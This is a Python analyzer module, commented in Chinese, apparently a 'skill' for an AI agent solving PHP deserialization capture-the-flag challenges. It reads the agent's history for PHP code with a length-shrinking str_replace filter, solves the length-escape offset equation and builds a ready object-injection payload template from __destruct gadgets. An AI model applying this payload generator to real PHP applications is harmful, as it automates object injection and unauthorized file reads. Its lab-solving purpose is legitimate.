"""deserialization 技能分析器：识别"改变序列化长度"的过滤器，并把偏移方程解出来。

这类题的死结通常不是"想不出有长度错位"，而是**算到奇偶性就卡住**：
每次替换缩短 Δ 字节，而 `s:<len>` 仍是替换前的值，解析器会多读 Δ×k 字节；
需要吞掉的前缀长度 `12 + digits(len(key)) + len(key) + digits(L)` 一旦是奇数，
`Δ=2` 时 `2k` 永远匹配不上——但把下一个属性的长度 pad 到 3 位数，前缀就 +1，奇偶翻转。

分析器把这一步算好，直接给出 k、填充量和 payload 模板，避免模型在本地反复手推。
"""

from __future__ import annotations

import re
from typing import Any, Dict, List, Optional, Tuple

SERIALIZE_RE = re.compile(r"serialize\s*\(", re.IGNORECASE)
REPLACE_RE = re.compile(
    r"str_replace\s*\(\s*(?P<q1>['\"])(?P<needle>.*?)(?P=q1)\s*,\s*(?P<q2>['\"])(?P<repl>.*?)(?P=q2)",
    re.IGNORECASE | re.DOTALL,
)
CLASS_RE = re.compile(r"class\s+(?P<name>\w+)\s*\{(?P<body>.*?)\}", re.DOTALL)
PROP_RE = re.compile(r"(?:public|protected|private)\s+\$(\w+)", re.IGNORECASE)
NEW_RE = re.compile(r"new\s+(\w+)\s*\(", re.IGNORECASE)
DESTRUCT_FILE_RE = re.compile(
    r"\$this->(?P<prop>\w+)\s*===?\s*(?P<q>['\"])(?P<value>[^'\"]+)(?P=q)", re.IGNORECASE)
INCLUDE_OR_LOAD_RE = re.compile(r"file_get_contents|include|require|readfile", re.IGNORECASE)


def _digits(value: int) -> int:
    return len(str(abs(int(value))))


def _prefix_length(key: str, value_len: int) -> int:
    """`";s:<keylen>:"<key>";s:<len>:"` 的字节长度。"""
    return 12 + _digits(len(key)) + len(key) + _digits(value_len)


def _find_source(history: List[Dict[str, Any]]) -> Tuple[str, Optional[int]]:
    for item in history or []:
        output = (item.get("tool_result") or {}).get("output")
        text = str(output) if output else str(item.get("observation") or "")
        if SERIALIZE_RE.search(text) and REPLACE_RE.search(text):
            return text, item.get("step")
    return "", None


def _classes(source: str) -> Dict[str, str]:
    return {name: body for name, body in CLASS_RE.findall(source)}


def _serialized_class(source: str, classes: Dict[str, str]) -> Optional[str]:
    match = NEW_RE.search(source)
    if match and match.group(1) in classes:
        return match.group(1)
    # 退而求其次：取第一个有两个以上属性的类
    for name, body in classes.items():
        if len(PROP_RE.findall(body)) >= 2:
            return name
    return None


def _gadget_template(source: str, classes: Dict[str, str]) -> Optional[str]:
    """按 `__destruct` 里的比较条件生成目标对象序列化串。"""
    for name, body in classes.items():
        if "__destruct" not in body:
            continue
        match = DESTRUCT_FILE_RE.search(body)
        if not match:
            continue
        prop, value = match.group("prop"), match.group("value")
        return (f'O:{len(name)}:"{name}":1:{{'
                f's:{len(prop)}:"{prop}";s:{len(value)}:"{value}";}}')
    return None


def _best_layout(key: str, delta: int, min_len: int) -> Optional[Tuple[int, int, int]]:
    """求解 Δ×k = prefix_length(key, L)，返回 (k, L, digits)。

    L 必须能容纳 payload 本身（``min_len``），且其位数决定前缀长度；
    因此按位数从少到多找第一个可行解。
    """
    if delta <= 0:
        return None
    for digits in range(1, 6):
        low = 1 if digits == 1 else 10 ** (digits - 1)
        high = 10 ** digits - 1
        length = max(low, min_len)
        if length > high:
            continue
        prefix = _prefix_length(key, length)
        if prefix % delta:
            continue  # 该位数下前缀长度不是 Δ 的整数倍
        k = prefix // delta
        if k < 1 or k > 200:
            continue
        return k, length, digits
    return None


def analyze(history: List[Dict[str, Any]], facts: Dict[str, Any]) -> List[Dict[str, Any]]:
    source, step = _find_source(history)
    if not source:
        return []
    replace = REPLACE_RE.search(source)
    if not replace:
        return []

    needle, repl = replace.group("needle"), replace.group("repl")
    delta = len(needle) - len(repl)
    if delta <= 0 or not needle:
        return []

    classes = _classes(source)
    serialized_class = _serialized_class(source, classes)
    props = PROP_RE.findall(classes.get(serialized_class or "", "")) or ["str1", "str2"]
    key = props[1] if len(props) >= 2 else "str2"

    gadget = _gadget_template(source, classes)
    # payload 至少需要：`";s:<keylen>:"<key>";` + 目标对象 + 收尾 `}`
    min_len = len(f'";s:{len(key)}:"{key}";') + len(gadget or "") + 1
    layout = _best_layout(key, delta, min_len)
    notes: List[str] = []

    if layout is None:
        notes.append(
            f"[反序列化·长度错位] 检测到 str_replace('{needle}','{repl}')（每次缩短 {delta} 字节），"
            f"但按常见长度解不出偏移；需要手动确认属性名/长度字段格式。"
        )
    else:
        k, length, digits = layout
        prefix = _prefix_length(key, length)
        notes.append(
            f"[反序列化·长度错位] 检测到 str_replace('{needle}','{repl}')：每次命中缩短 {delta} 字节，"
            f"而 s:<len> 仍按替换前计算 ⇒ 解析器会多读 {delta}×k 字节。"
            f"取 {props[0] if props else 'str1'} = '{needle}'×{k}（{len(needle) * k} 字节，替换后 "
            f"{len(repl) * k} 字节），并把 {key} 的长度 pad 到 {length}（{digits} 位数），"
            f"则需吞掉的前缀 `\";s:{len(key)}:\"{key}\";s:{length}:\"` 恰好 {prefix} 字节 = {delta}×{k}，"
            f"解析器会正好落在 {key} 的第一个字节上。"
        )
        if gadget:
            notes.append(
                f"[反序列化·payload 模板] {key} 以 `\";s:{len(key)}:\"{key}\";{gadget}` 开头，"
                f"其余字节用来把长度补到 {length}（多出来的部分放进对象内的无用属性最稳）。"
            )

    if INCLUDE_OR_LOAD_RE.search(source):
        notes.append("[反序列化·判据] 目标是用魔术方法读取文件：对象一旦被实例化，即使后续解析失败，"
                     "__destruct 通常仍会执行，所以「页面没报错」不等于「对象没创建」。")

    notes.append("[过滤类型] 这是 str_replace 字符串替换（改变长度），不是 token 黑名单 ⇒ bypass_lab 不适用。")

    return [{
        "id": "length-shrink",
        "text": " ".join(notes),
        "data": {"needle": needle, "replacement": repl, "delta": delta,
                 "key": key, "layout": layout, "source_step": step, "gadget": gadget},
    }]
